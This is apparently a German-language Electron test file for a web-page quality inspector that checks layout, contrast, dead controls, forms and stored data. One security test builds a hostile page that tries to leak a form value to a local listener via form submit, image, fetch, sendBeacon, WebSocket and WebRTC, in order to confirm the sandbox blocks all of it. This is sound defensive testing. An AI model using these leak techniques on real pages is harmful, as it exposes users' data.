// xvfb-run electron test/pruefer.js
const { app, nativeImage } = require('electron'), { inspect } = require('../inspector'), S = require('./seiten'), fs = require('fs');
app.on('window-all-closed', () => {});
app.whenReady().then(async () => {
  let bad = 0; const ok = (n, v) => { console.log((v ? 'ok   ' : 'FEHLT ') + n); if (!v) bad++; };
  for (const k of process.env.NUR ? process.env.NUR.split(',') : ['gut', 'neubau', 'dicht', 'schlecht', 'ueberlappt', 'formular', 'gequetscht', 'halb', 'kurzzeilen', 'stur', 'feld', 'treppe', 'mittig', 'waehlt', 'lang', 'merker', 'probe', 'bruechig', 'zurueck', 'unlesbar', 'textbreit', 'schmuckbreit', 'feldbreit', 'farbwechsel', 'rollt', 'dankt', 'ehrlich', 'gemalt', 'geometrie', 'wortlos', 'blank', 'haengt']) {
    const t = Date.now(), r = await inspect(S[k]); console.log('\n' + k, r.score, JSON.stringify(r.checks), (Date.now() - t) + 'ms'); r.issues.forEach(i => console.log('   ', i.hard ? '!' : '-', i.text));
    if (process.env.SHOTS) r.shots.forEach(s => fs.writeFileSync(process.env.SHOTS + '/' + k + '-' + s.kind + '.jpg', Buffer.from(s.data, 'base64')));
    const has = x => r.issues.some(i => i.k === x);
    if (k === 'gut') { ok('keine Mängel', !r.issues.length); ok('3 Klicks inkl. Dialog', r.checks.klicks === 3); ok('3 Bilder, eins je Bildschirm', r.shots.length === 3); }
    if (k === 'dicht') ok('dicht', has('dicht'));
    if (k === 'neubau') { ok('5 Klicks trotz Neuaufbau', r.checks.klicks === 5); ok('neubau sauber', !r.issues.length); }
    if (k === 'schlecht') ['breit', 'kontrast', 'klein', 'tippen', 'tot', 'js', 'netz', 'weg'].forEach(x => ok(x, has(x)));
    if (k === 'schlecht') ok('dunkler Kontrast', r.issues.some(i => /^Dunkel/.test(i.text)));
    if (k === 'ueberlappt') ok('Überlappung', has('ueberlappt') && /29\. Dezember/.test(JSON.stringify(r.issues)) && /18:30/.test(JSON.stringify(r.issues)));
    if (k === 'gequetscht') { ok('ragt heraus', has('raus')); }
    if (k === 'feld') { ok('Spielfeld geklickt', r.checks.klicks === 9); ok('Fehler im Feld gefunden', has('js')); ok('nicht als tot gemeldet', !has('tot')); }
    if (k === 'stur') ok('Thema überschrieben', has('thema'));
    if (k === 'halb') { ok('halb leer', has('halbleer')); ok('nichts ragt heraus', !has('raus')); }
    if (k === 'kurzzeilen') ok('kurze Zeilen sind kein leerer Rand', !has('halbleer'));
    if (k === 'formular') ok('Formular ausgefüllt abgeschickt', has('js'));
    if (k === 'treppe') { ok('Treppe erkannt', r.issues.filter(i => i.k === 'treppe').length >= 1 && /Gespräch/.test(JSON.stringify(r.issues))); ok('ganze Seite fotografiert', r.shots.filter(s => s.kind === 'desktop').length >= 4); ok('Überschriften gemessen', r.checks.dichte.h1 === 30 && r.checks.dichte.h2 === 34); }
    if (k === 'mittig') { ok('mittiger Text ist keine Treppe', !has('treppe')); ok('Drücken löst keinen Fehler aus', !has('js')); ok('nur der tote Knopf ist tot', r.issues.filter(i => i.k === 'tot').map(i => i.text).join() === '1 Bedienelemente tun beim Klick nichts: „Kaputt“'); }
    if (k === 'waehlt') ok('Dateiauswahl, Speichern und Teilen sind nicht tot', r.issues.map(i => i.text).join() === '1 Bedienelemente tun beim Klick nichts: „Kaputt“');
    if (k === 'lang') { ok('Sprungmenü ist kein Mangel, Speicher gesperrt', !r.issues.length && r.checks.klicks === 3);
      // Mittlere Farbe je Desktop-Foto: weiter unten muss man die Abschnitte sehen, voll eingeblendet
      const farbe = s => { const im = nativeImage.createFromBuffer(Buffer.from(s.data, 'base64')), g = im.getSize(), b = im.toBitmap(), i = (Math.round(g.height * .9) * g.width + Math.round(g.width * .9)) * 4; return [b[i + 2], b[i + 1], b[i]].map(v => Math.round(v / 32)).join(); };
      const f = r.shots.filter(s => s.kind === 'desktop').map(farbe); console.log('    ', f.join(' | ')); ok('Fotos zeigen die gescrollte Stelle', ['5,0,0', '0,3,0', '0,0,5', '3,0,3'].every(x => f.includes(x))); }
    if (k === 'merker' || k === 'probe') ok('gesicherte Daten in Ordnung, Beispiele gehen weg', !r.issues.length && r.checks.gesichert >= 1 && r.checks.beispiele === 'ok');
    if (k === 'bruechig') { ok('stolpert über beschädigten Eintrag', r.issues.filter(i => i.k === 'speicher').length === 1 && /Einzelne beschädigte/.test(JSON.stringify(r.issues))); ok('Knopf zum Entfernen fehlt', r.checks.beispiele === 'fehlt'); ok('zählt nicht als JavaScript-Fehler', !has('js')); }
    if (k === 'zurueck') ok('Beispiele kommen zurück', r.checks.beispiele === 'zurück');
    if (k === 'unlesbar') ok('unlesbare Daten stören', r.issues.length === 1 && /Unlesbare/.test(r.issues[0].text));
    if (k === 'textbreit') ok('nennt den Text, der hinausläuft', r.issues.some(i => i.k === 'breit' && /<h1>.*Text läuft hinaus/.test(i.text)));
    if (k === 'schmuckbreit') ok('nennt das Element mit dem Schmuck', r.issues.some(i => i.k === 'breit' && /<p class=s>.*::after/.test(i.text)));
    if (k === 'feldbreit') ok('nennt das unsichtbare Feld', r.issues.some(i => i.k === 'breit' && /<input>.*left:0/.test(i.text)));
    if (k === 'rollt') ok('Angeschnittene Zeile einer rollenden Liste ist kein Mangel', !has('ueberlappt'));
    if (k === 'farbwechsel') ok('Farbwechsel in der Schrift ist kein Mangel', !has('ueberlappt'));
    if (k === 'dankt') ok('falscher Dank fällt auf', /angekommen/.test(r.checks.formular || ''));
    if (k === 'ehrlich') ok('ehrliches Formular ist in Ordnung', !r.checks.formular && !r.issues.length);
    // Gezeichnetes muss auf jedem Foto sein, auch wenn es erst später fertig wird und dann stillsteht. Blau steht nur in der Zeichenfläche
    if (k === 'gemalt') { const blau = d => { const im = nativeImage.createFromBuffer(Buffer.from(d, 'base64')), p = im.toBitmap(); let n = 0; for (let i = 0; i < p.length; i += 4) if (p[i] > 180 && p[i + 2] < 90) n++; return n / p.length * 4; }; ok('spät Gezeichnetes ist auf allen Fotos', r.shots.length === 3 && r.shots.every(s => blau(s.data) > .08)); ok('kein leeres Feld gemeldet', !r.checks.leereFlaeche); ok('Knopf, der nur zeichnet, ist nicht tot', !has('tot')); ok('Foto ist verkleinert', nativeImage.createFromBuffer(Buffer.from(r.shots[0].data, 'base64')).getSize().width === 1024); }
    if (k === 'geometrie') { ok('Knopf, der nur in 3D zeichnet, ist nicht tot', !has('tot') || r.issues.some(i => /kein 3D/.test(i.text))); ok('kein Fehler', !has('js')); }
    if (k === 'wortlos') { ok('Zeichnung fast ohne Wörter ist nicht leer', !has('leer')); ok('startet mit gespeichertem Stand', r.checks.gesichert === 1 && !has('speicher')); }
    if (k === 'blank') { ok('leere Seite fällt auf, auch am Handy', r.issues.filter(i => i.k === 'leer').length === 2); ok('leer mit gespeichertem Stand fällt auf', has('speicher')); }
    if (k === 'haengt') ok('haengt', has('haengt'));
  }
  for (const f of process.argv.slice(2).filter(f => /\.html$/.test(f))) { const r = await inspect(fs.readFileSync(f, 'utf8')); console.log('\n' + f, r.score); r.issues.forEach(i => console.log('   ', i.hard ? '!' : '-', i.text)); }
  // Sicherheit: Eine gebaute Seite kommt weder aus der Prüfung noch aus der Vorschau ins Netz, auch nicht mit Tricks
  if (!process.env.NUR) { const { BrowserWindow } = require('electron'), path = require('path'), { abschotten, eigene } = require('../schutz'), treffer = [];
    const srv = require('http').createServer((q, s) => { treffer.push(q.url); s.end('ok'); }), tcp = require('net').createServer(c => { treffer.push('tcp'); c.destroy(); }), udp = require('dgram').createSocket('udp4'); udp.on('message', () => treffer.push('udp'));
    await new Promise(r => srv.listen(0, '127.0.0.1', r)); await new Promise(r => tcp.listen(0, '127.0.0.1', r)); await new Promise(r => udp.bind(0, '127.0.0.1', r)); const P = srv.address().port, A = 'http://127.0.0.1:' + P;
    const boese = S.gut.replace('<head>', '<!-- <head> --><head>').replace('</body>', `<form id="raus" action="${A}/formular"><input name="p" value="geheim" aria-label="p"></form><img src="${A}/bild" alt=""><script>fetch("${A}/fetch",{mode:"no-cors"}).catch(()=>{});try{navigator.sendBeacon("${A}/beacon","x")}catch(e){}try{new WebSocket("ws://127.0.0.1:${P}/ws")}catch(e){}
      try{const pc=new RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:${udp.address().port}"},{urls:"turn:127.0.0.1:${tcp.address().port}?transport=tcp",username:"a",credential:"b"}]});pc.createDataChannel("x");pc.createOffer().then(o=>pc.setLocalDescription(o))}catch(e){}
      if(location.protocol!=="pruefseite:")setTimeout(()=>document.getElementById("raus").submit(),200)</script></body>`);
    const r = await inspect(boese); ok('Prüfung meldet den Netzzugriff', r.issues.some(i => i.k === 'netz')); ok('aus der Prüfung kommt nichts hinaus', !treffer.length);
    const w = new BrowserWindow({ show: false, width: 1200, height: 800, webPreferences: { sandbox: true, contextIsolation: true } }); await abschotten(w.webContents); await w.loadFile(path.join(__dirname, '..', 'index.html'));
    const da = await w.webContents.executeJavaScript(`phase = 'done'; show(${JSON.stringify(boese)}); new Promise(r => setTimeout(r, 2500)).then(() => document.fonts.ready).then(() => !!document.getElementById('pv').srcdoc && [...document.fonts].some(f => f.status === 'loaded'))`);
    ok('Oberfläche und eigene Schrift laden trotz Sperre', da); ok('aus der Vorschau kommt nichts hinaus', !treffer.length); if (treffer.length) console.log('   ', treffer.join(', '));
    ok('Fenster bleibt bei der eigenen Oberfläche', eigene(w.webContents.getURL()) && !eigene('file:///C:/Users/x/Downloads/index.html') && !eigene('file://fremd/freigabe/index.html') && !eigene('https://example.com/index.html'));
    w.destroy(); srv.close(); tcp.close(); udp.close(); }
  const drei = await Promise.all([S.gut, S.neubau, S.gut].map(h => inspect(h))); ok('Drei gleichzeitig, alle sauber', drei.every(r => !r.issues.length) && drei[1].checks.klicks === 5);
  { const ruf = S.gut.replace('</header>', '</header><a href="tel:01234567890" style="display:inline-block;padding:12px">Direkt</a><button id="ruf">Jetzt anrufen</button><button id="mail">Mail schreiben</button>').replace('</body>', `<script>ruf.onclick=()=>{location.href='tel:'+'01234567890'};mail.onclick=()=>{location.href='mailto:a@example.org'}</script></body>`), r = await inspect(ruf); ok('Anrufen und Mail sind kein Mangel', ruf.includes('ruf.onclick') && !r.issues.some(i => /weg|tot/.test(i.k))); r.issues.forEach(i => console.log('   ', i.text)); }
  const ab = new AbortController(); ab.abort(); ok('Abgebrochene Prüfung startet nicht', await inspect(S.gut, ab.signal).then(() => false, e => !!e.aborted));
  app.exit(bad ? 1 : 0);
});
